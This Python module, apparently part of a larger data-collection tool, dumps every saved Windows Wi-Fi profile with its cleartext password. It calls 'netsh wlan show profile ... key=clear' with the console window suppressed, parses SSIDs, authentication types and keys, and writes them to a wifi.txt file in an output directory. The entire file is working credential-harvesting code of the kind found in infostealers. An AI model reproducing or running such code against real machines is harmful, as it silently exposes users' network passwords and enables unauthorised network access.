"""Saved Wi-Fi profiles with cleartext keys (netsh)."""

import re
import subprocess

from .util import IS_WIN, log

PROFILE_RE = re.compile(r"All User Profile\s*:\s*(.+)\r?$", re.MULTILINE)
KEY_RE = re.compile(r"Key Content\s*:\s*(.+)\r?$", re.MULTILINE)
AUTH_RE = re.compile(r"Authentication\s*:\s*(.+)\r?$", re.MULTILINE)


def _netsh(*args):
    try:
        out = subprocess.run(
            ["netsh", *args], capture_output=True, timeout=20,
            creationflags=0x08000000 if IS_WIN else 0,
        )
        return out.stdout.decode("utf-8", "replace") + out.stderr.decode("utf-8", "replace")
    except Exception as exc:  # noqa: BLE001
        log.debug("netsh: %r", exc)
        return ""


def extract(out_dir):
    if not IS_WIN:
        return 0
    names = {m.strip() for m in PROFILE_RE.findall(_netsh("wlan", "show", "profiles"))}
    rows = []
    for name in names:
        dump = _netsh("wlan", "show", "profile", name, "key=clear")
        key = KEY_RE.search(dump)
        auth = AUTH_RE.search(dump)
        rows.append((name, auth.group(1).strip() if auth else "", key.group(1).strip() if key else ""))
    if not rows:
        return 0
    path = out_dir / "wifi.txt"
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(
        "# ssid\tauth\tpassword\n" + "\n".join("\t".join(r) for r in rows) + "\n",
        encoding="utf-8", errors="replace",
    )
    log.info("wifi: %d profiles", len(rows))
    return len(rows)
